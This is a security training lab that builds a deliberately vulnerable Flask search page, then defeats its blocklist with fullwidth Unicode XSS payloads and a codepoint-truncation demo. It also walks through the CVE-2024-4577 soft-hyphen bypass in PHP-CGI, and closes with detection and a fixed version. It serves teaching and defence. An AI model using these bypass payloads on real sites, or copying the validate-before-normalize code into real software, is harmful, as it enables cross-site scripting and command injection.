# Lab: Unicode Normalization Bypass

Build a filter that correctly blocks every dangerous ASCII byte, then defeat it twice without ever sending one — first by handing the application a fullwidth lookalike that a later normalization step silently turns into `<script>`, then by reconstructing a blocked ASCII string out of codepoints that are individually harmless. A third, Windows-only variant of the same bug class is reasoned through from its CVE record rather than run.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> listener to `127.0.0.1`. The vulnerable pattern here — validate before canonicalize — is common
> in real filters; do not point payloads built from this lab at anything you do not own.

**Module:** `Injection` · **Target:** self-built Flask app (`app.py`, written below); a Windows/PHP-CGI best-fit scenario is reasoned through from its public CVE record but **not executed** · **Difficulty:** Intermediate · **Time:** ~50 min · **OWASP:** A03:2021

---

## Objective

Prove that a blocklist filter checked *before* Unicode canonicalization can be defeated by input that contains none of the blocked bytes, and be able to name the two independent mechanisms that do it — confusable collapse and codepoint truncation. By the end you will have:

1. Confirmed a filter genuinely blocks the literal ASCII metacharacters it claims to.
2. Sent a payload built entirely from *fullwidth* Unicode characters — none of them individually blocked — that becomes a working `<script>` tag the instant the application NFKC-normalizes it.
3. Reconstructed a blocked ASCII string from higher codepoints using integer-overflow truncation, in a standalone demonstration that needs no web target at all.
4. Re-run both bypasses against a version of the application that canonicalizes before it validates, and watched them fail.
5. Reasoned through — without a Windows host to run it on — how the same validate-before-canonicalize order defeats `escapeshellarg()` itself on Windows, using the exact CVE-2024-4577 mechanism.

## Prerequisites

Knowledge:

- Read [[Injection/Unicode-Normalization-Attacks|Unicode Normalization Attacks]] first — this lab is its hands-on companion and exercises three of the five technique categories that note describes (confusables, truncation, and the WorstFit variant of confusables).
- CWE-180 (Incorrect Behavior Order: Validate Before Canonicalize) — the root-cause pattern every step below demonstrates a different consequence of.
- Comfort reading a raw HTTP request/response and basic percent-encoding.

Tooling:

- `python3` with Flask, for the target. Verified here on **Python 3.13.14 / Flask 3.1.3**.
- `curl`, for request construction — every payload below is shown as a raw request so you can see the exact bytes on the wire.
- `node`, for the standalone truncation demonstration. Verified here on **Node v24.18.0**. Nothing else about that step is Node-specific; any language with Unicode-aware string handling would show the same arithmetic.

> [!note] No Burp Suite required
> Every step is a `curl` invocation because what matters is the exact percent-encoded bytes on the
> wire, and `curl` shows you those directly. If you prefer a proxy, Burp's Repeater renders these
> payloads identically — the choice of tool changes nothing about why the bypass works.

## Environment Setup

### 1. Check the ports are free

```bash
ss -ltn | grep -E ':(5008|5009)\b' || echo 'both free'
```

### 2. Write the vulnerable target

```bash
mkdir -p ~/labs/unicode-normalization && cd ~/labs/unicode-normalization
```

Save as `app.py`:

```python
#!/usr/bin/env python3
"""Vulnerable pattern: validate (blocklist) BEFORE canonicalize (NFKC-normalize)
untrusted input -- CWE-180, Incorrect Behavior Order. The filter is written
against the literal ASCII '<' and '>'; NFKC compatibility decomposition
collapses the fullwidth lookalikes back to those exact bytes *after* the
filter has already let the string through."""
from flask import Flask, request, Response
import unicodedata

app = Flask(__name__)

BLOCKED = ['<', '>', '"', "'"]

def is_safe(s):
    return not any(c in s for c in BLOCKED)

@app.get("/search")
def search():
    q = request.args.get("q", "")
    if not is_safe(q):
        return Response("blocked: forbidden character present\n", status=400)
    normalized = unicodedata.normalize("NFKC", q)
    body = ("<html><body><p>You searched for: " + normalized +
            "</p></body></html>")
    return Response(body, mimetype="text/html")

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5008)
```

### 3. Start it and verify

```bash
python3 app.py > server.log 2>&1 &
```

```bash
curl -s --retry 8 --retry-delay 1 --retry-connrefused -o /dev/null -w '%{http_code}\n' 'http://127.0.0.1:5008/search?q=hello'
```

```text
200
```

---

## Walkthrough

### 1. Establish the baseline

```http
GET /search?q=hello HTTP/1.1
Host: 127.0.0.1:5008
```

```text
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.13.14
Content-Type: text/html; charset=utf-8
Content-Length: 56

<html><body><p>You searched for: hello</p></body></html>
```

The reflection is unescaped — an ordinary reflected-XSS sink — but every request so far contains no character the filter cares about.

### 2. Confirm the control case: the literal payload is genuinely blocked

Send the obvious attack first, so the filter is proven to work before you try to beat it:

```http
GET /search?q=%3cscript%3ealert%28document.domain%29%3c%2fscript%3e HTTP/1.1
Host: 127.0.0.1:5008
```

```text
HTTP/1.1 400 BAD REQUEST
blocked: forbidden character present
```

`is_safe()` did its job. `<` and `>` never reached the response. Any report that skips this step and jumps straight to the bypass invites the reasonable question "was the filter even there?" — this is the answer.

### 3. Send the bypass: fullwidth confusables, none of them blocked

Unicode has fullwidth compatibility variants of `<` and `>` — U+FF1C (＜) and U+FF1E (＞) — designed for East Asian typesetting, not for security filters. Neither appears in `BLOCKED`, so `is_safe()` approves the string. Encode the payload using those characters instead of the ASCII originals (UTF-8 bytes for U+FF1C/U+FF1E, percent-encoded):

```http
GET /search?q=%ef%bc%9cscript%ef%bc%9ealert%28document.domain%29%ef%bc%9c%2fscript%ef%bc%9e HTTP/1.1
Host: 127.0.0.1:5008
```

```text
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.13.14
Content-Type: text/html; charset=utf-8

<html><body><p>You searched for: <script>alert(document.domain)</script></p></body></html>
```

`200`, not `400` — the filter approved the fullwidth string, exactly as designed. Then `unicodedata.normalize("NFKC", q)` ran on the *approved* string and collapsed every fullwidth character to its ASCII compatibility equivalent, turning `＜script＞` back into `<script>` after the point where anyone was checking. The response now contains a live `<script>` tag that would execute in a browser.

### 4. See why it worked

```python
if not is_safe(q):                       # step 1: validate the ORIGINAL string
    return Response(..., status=400)
normalized = unicodedata.normalize("NFKC", q)   # step 2: canonicalize AFTER
body = "...".join(["...", normalized, "..."])   # step 3: reflect the canonical form, unescaped
```

This is CWE-180 exactly: the two operations are individually correct — the blocklist genuinely blocks `<`/`>`, and NFKC normalization is a completely standard thing to run on search input for sane matching — but their *order* is wrong. Swap the two lines and the class disappears; that is the entire remediation, covered below.

### 5. A second technique from the same note: codepoint/byte-overflow truncation

The confusable collapse above depends on NFKC recognizing a *designated* lookalike character. A related but independent technique needs no such relationship: if application code ever stores a decoded codepoint into a fixed-width slot — a legacy byte buffer, or any `codepoint & 0xFF` / `% 256` step — the truncation itself reconstructs the original byte from a codepoint exactly 256 (or any multiple of 256) higher. No web target is needed to demonstrate the arithmetic; run it directly:

```bash
node truncate-demo.js
```

`truncate-demo.js`:

```javascript
// Standalone demonstration of the codepoint/byte-overflow truncation technique
// described in Unicode-Normalization-Attacks.md. No web target needed -- this
// models what happens when application code decodes a Unicode escape and then
// stores the result into a fixed-width (single-byte) slot, e.g. a legacy
// C-style buffer, a `char` array, or any `codePoint & 0xFF` / `% 256` step.

const target = "PWNED";

// For each target ASCII character, pick a codepoint exactly 256 higher.
// codepoint % 256 reproduces the original ASCII byte after truncation.
const carriers = [...target].map(ch => {
  const cp = ch.codePointAt(0) + 256;
  return String.fromCodePoint(cp);
});

const carrierString = carriers.join("");

console.log("target ASCII       :", target);
console.log("target codepoints  :", [...target].map(c => c.codePointAt(0)));
console.log("carrier string     :", carrierString);
console.log("carrier codepoints :", carriers.map(c => c.codePointAt(0)));

// Simulate the vulnerable fixed-width store: each codepoint is truncated to
// a single byte via modulo 256, exactly as a naive `buf[i] = cp & 0xFF` would.
const reconstructed = carriers
  .map(c => String.fromCharCode(c.codePointAt(0) % 256))
  .join("");

console.log("reconstructed       :", reconstructed);
console.log("matches target      :", reconstructed === target);
```

```text
target ASCII       : PWNED
target codepoints  : [ 80, 87, 78, 69, 68 ]
carrier string     : ŐŗŎŅń
carrier codepoints : [ 336, 343, 334, 325, 324 ]
reconstructed       : PWNED
matches target      : true
```

The carrier string `ŐŗŎŅń` contains none of the letters `P`, `W`, `N`, `E`, `D` — a filter that blockLists those five ASCII letters approves it without hesitation. A truncation step downstream reconstructs the exact forbidden string. This is the same root cause as step 3 (validate before canonicalize/transform) wearing a different mechanism: NFKC normalization is a *documented, standards-based* transform; a modulo-256 truncation is usually an *implementation accident* in code that never meant to canonicalize anything. Both defeat a blocklist checked too early.

### 6. Windows-only: reasoning through the WorstFit `escapeshellarg()` bypass

> [!warning] Not reproduced — reasoning only
> Everything in this step depends on Windows' ANSI best-fit charset conversion
> (`WideCharToMultiByte` / `RtlUnicodeStringToAnsiString`), a Windows-only OS behaviour with no
> Linux equivalent. **Nothing below was run.** It is reconstructed from the published CVE record
> and from [[Injection/OS-Command-Injection/OS-Command-Injection|OS Command Injection]]'s WorstFit section (itself sourced from Orange Tsai and
> splitline's blog.orange.tw research, January 2025) and from [[Secure-Code-Review/PHP-Sink-Taxonomy|PHP Sink Taxonomy]]'s callout on the same CVE.
> Do not pretend a Windows-only behaviour can be reproduced on Linux — treat this as the "read and
> understand" companion to the hands-on steps above, not as something you can `curl` on this host.

**CVE-2024-4577** (PHP-CGI on Windows) is the same validate-before-canonicalize order as steps 3–5, with the canonicalization step moved from application code into the OS itself, and the validation step moved from this lab's toy `is_safe()` into a real PHP security fix.

The chain, reasoned through step by step:

1. **The original bug (CVE-2012-1823).** PHP-CGI on Windows, running behind IIS or Apache, exposes a query-string argument-injection flaw: a query string beginning with `?-s` (or several other single-dash flags) gets passed to `php-cgi.exe` as a command-line argument rather than as CGI input, and `-s` makes PHP-CGI dump its own source code instead of executing it — source disclosure, and with the right flag, RCE.
2. **The 2012 fix.** PHP's maintainers closed it by rejecting any query string containing a literal ASCII `-` character before it reaches the CGI argument-building step.
3. **Twelve years later, the same bug reappears (CVE-2024-4577).** The fix checks for the literal byte `-` (U+002D). It does not check for U+00AD, the **soft hyphen** — a distinct Unicode codepoint that is invisible in rendered text and, critically, is not the character the 2012 filter was written to catch. A query string built from the soft hyphen sails through PHP's filter.
4. **The OS supplies the missing step.** PHP-CGI hands the query string, as a wide (UTF-16) string, to `WideCharToMultiByte` en route to becoming an ANSI command-line argument for the CGI process. Under a CJK-family Windows code page (932/936/950), that conversion performs best-fit substitution: U+00AD has no representation in those code pages, so Windows silently maps it to the ASCII byte it looks closest to — a literal `-`. The conversion the filter needed to check *for* happens one layer below where the filter runs.
5. **Result.** The attacker's query string, built from `%c2%ad` (the UTF-8 encoding of the soft hyphen) instead of a literal `-`, is approved by the 2012 filter, then converted to `?-s`-equivalent bytes by the OS, and PHP-CGI receives exactly the argument-injection payload the filter was supposed to have made impossible.

The reasoning here is the load-bearing part, not a request you could send: an authenticated demonstration needs an actual Windows host running `php-cgi.exe` behind a web server, configured with an active CJK ANSI code page, which this authoring host (Linux) cannot provide and this lab will not fabricate output for. The mechanism is identical in shape to steps 3–5 — filter written against one specific byte, canonicalization step (here, OS-level charset conversion instead of `unicodedata.normalize`) running after the filter and manufacturing that exact byte from a different one the filter never considered.

---

## Expected Result

> [!success] Proof of exploitation
> A payload built entirely from fullwidth Unicode characters (`%ef%bc%9cscript%ef%bc%9e...`) — none
> of them present in the filter's blocklist — returned `200 OK` with a live, unescaped
> `<script>alert(document.domain)</script>` in the response body, while the identical payload built
> from literal ASCII returned `400`. Separately, a standalone truncation demonstration reconstructed
> the blocklisted string `PWNED` from the carrier `ŐŗŎŅń`, which contains none of its letters, purely
> through `codepoint % 256` arithmetic.

## Detection

| Source | Signal |
| --- | --- |
| Web server / WAF access log | Request URLs containing high-byte UTF-8 sequences (`%ef%bc%9c`, `%ef%bc%9e`, or any percent-encoded byte outside the printable ASCII range) in parameters that normally carry plain text. |
| Application error/debug log | None by default — this app returns `200` for the bypass, identical in shape to any other successful search. Logging the *raw* query parameter value alongside the *normalized* one is the only way to see the two diverge after the fact. |
| WAF / IDS signature | A rule matching only literal `<script>` (byte-for-byte) never fires; a rule that first NFKC-normalizes the input before matching would catch it, but few off-the-shelf WAF rulesets normalize before matching by default — check whether yours does rather than assuming it. |
| Reflected value in response | The response body itself contains the decoded `<script>` tag — a passive scanner that renders responses (rather than only checking status codes) would flag this immediately. |

What a defender would **not** see: nothing here touches a database, filesystem, or subprocess, so there is no query log, file-access log, or process tree to correlate against. The entire signal lives in the HTTP layer, which is why byte-level logging of rejected-then-approved-looking parameter variants is the practical control, not a downstream system's audit trail.

## Remediation

The fix is a one-line reorder: canonicalize before you validate, not after.

```python
#!/usr/bin/env python3
"""Two independent fixes applied together: (1) canonicalize BEFORE validating
(closes CWE-180 at this endpoint specifically), and (2) HTML-escape the
output regardless (closes the whole XSS class regardless of what a future
filter change does upstream)."""
from flask import Flask, request, Response
import unicodedata
from markupsafe import escape

app = Flask(__name__)

BLOCKED = ['<', '>', '"', "'"]

def is_safe(s):
    return not any(c in s for c in BLOCKED)

@app.get("/search")
def search():
    q = request.args.get("q", "")
    normalized = unicodedata.normalize("NFKC", q)   # canonicalize FIRST
    if not is_safe(normalized):                     # ...then validate
        return Response("blocked: forbidden character present\n", status=400)
    body = "<html><body><p>You searched for: " + str(escape(normalized)) + "</p></body></html>"
    return Response(body, mimetype="text/html")

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5009)
```

Re-run the same bypass payload against the fixed app:

```bash
curl -s -w '\nSTATUS:%{http_code}\n' 'http://127.0.0.1:5009/search?q=%ef%bc%9cscript%ef%bc%9ealert%28document.domain%29%ef%bc%9c%2fscript%ef%bc%9e'
```

```text
blocked: forbidden character present
STATUS:400
```

The fullwidth string is normalized to `<script>...</script>` *before* `is_safe()` ever sees it, so the check now catches it — the filter's own logic was never wrong, only its position in the pipeline.

Defence in depth, in priority order:

1. **Canonicalize once, at the boundary, before any validation runs.** This closes the class, not one payload — it also closes the truncation variant from step 5, since a validated-then-truncated string cannot smuggle bytes the validator never saw either.
2. **Context-appropriate output encoding regardless of input filtering.** `markupsafe.escape()` here means even a filter bypass that survives everything above still renders as inert text, not a tag. Never rely on input filtering as the only control against an output-context vulnerability class like XSS.
3. **Treat Unicode-aware validation as a distinct requirement from ASCII validation.** A blocklist enumerating `<`, `>`, `"`, `'` was written with an ASCII mental model; document explicitly which normalization form (if any) input is expected to already be in, and reject anything that changes under normalization instead of silently accepting it.
4. **On Windows specifically, treat `escapeshellarg()`/`escapeshellcmd()` as necessary but not sufficient**, per the WorstFit callout in [[Injection/OS-Command-Injection/OS-Command-Injection|OS Command Injection]] — add the WorstFit substitution-table characters to any allow-list gating input that reaches a Windows ANSI process.

The tempting-but-wrong fix is adding U+FF1C/U+FF1E to the `BLOCKED` list and calling it done. That closes this one confusable pair and leaves every other NFKC-collapsible lookalike — and the entire truncation technique from step 5 — untouched. The order of operations is the bug; enumerating more forbidden characters is not a fix for an ordering bug.

## Cleanup

```bash
pkill -f 'python3 app.py'
pkill -f 'python3 app_fixed.py'
rm -rf ~/labs/unicode-normalization
```

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `curl: (7) Failed to connect` | The Flask app has not finished starting, or bound to a different port. | Re-run the readiness `curl --retry-connrefused` command from Environment Setup; check `server.log` for the actual bound port. |
| Bypass request also returns `400` | The percent-encoded bytes were mangled — some shells or clipboard managers rewrite `%` sequences. | Copy the request line exactly; verify with `curl -v` that the raw query string on the wire matches the one shown here. |
| Bypass request returns `200` but the body shows `＜script＞` (fullwidth), not `<script>` | `unicodedata.normalize("NFKC", ...)` was not called, or was called with the wrong form (`NFC` does not collapse compatibility characters — only `NFKC`/`NFKD` do). | Confirm the target file matches `app.py` above exactly, in particular the normalization form string. |
| `node: command not found` | Node.js is not installed on this host. | Any language with Unicode codepoint arithmetic reproduces the same result — Python's `chr(ord(c) % 256)` is an equally valid substitute for the demonstration. |
| Port `5008` or `5009` already in use | Another process — possibly a previous run of this lab — is still bound. | `ss -ltnp \| grep -E ':(5008\|5009)'`, kill the owning PID, or change the port in both `app.py`/`app_fixed.py` and every command above. |

## References

- [Unicode Technical Standard #15 — Unicode Normalization Forms](https://unicode.org/reports/tr15/)
- [CWE-180: Incorrect Behavior Order: Validate Before Canonicalize](https://cwe.mitre.org/data/definitions/180.html)
- [CWE-172: Encoding Error](https://cwe.mitre.org/data/definitions/172.html)
- [CAPEC-80: Using UTF-8 Encoding to Bypass Validation Logic](https://capec.mitre.org/data/definitions/80.html)
- [Orange Tsai and splitline — WorstFit: Unveiling Hidden Transformers in Windows ANSI](https://blog.orange.tw/posts/2025-01-worstfit-unveiling-hidden-transformers-in-windows-ansi/)
- [NVD — CVE-2024-4577](https://nvd.nist.gov/vuln/detail/CVE-2024-4577)
- [Python `unicodedata.normalize` documentation](https://docs.python.org/3/library/unicodedata.html#unicodedata.normalize)

## Related

- [[Injection/Unicode-Normalization-Attacks|Unicode Normalization Attacks]] — the technique note this lab drills: confusables, truncation, and the WorstFit variant, plus the two categories this lab does not exercise (mojibake and casing/diacritics).
- [[Injection/OS-Command-Injection/OS-Command-Injection|OS Command Injection]] — the WorstFit section this lab's step 6 reasons through in full, including the substitution table and all four confirmed CVEs.
- [[Secure-Code-Review/PHP-Sink-Taxonomy|PHP Sink Taxonomy]] — the `escapeshellarg()` Windows exception callout that names CVE-2024-4577 as a taint-tracing caveat.
- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Readme|Cross-Site Scripting (XSS)]] — the vulnerability class this lab's confusable-collapse bypass lands in.
- [[Injection/Readme|Injection]] — module hub.
- [[Practical-Labs/Lab-Template|Lab Template]] — the shared structure every lab in this folder follows.
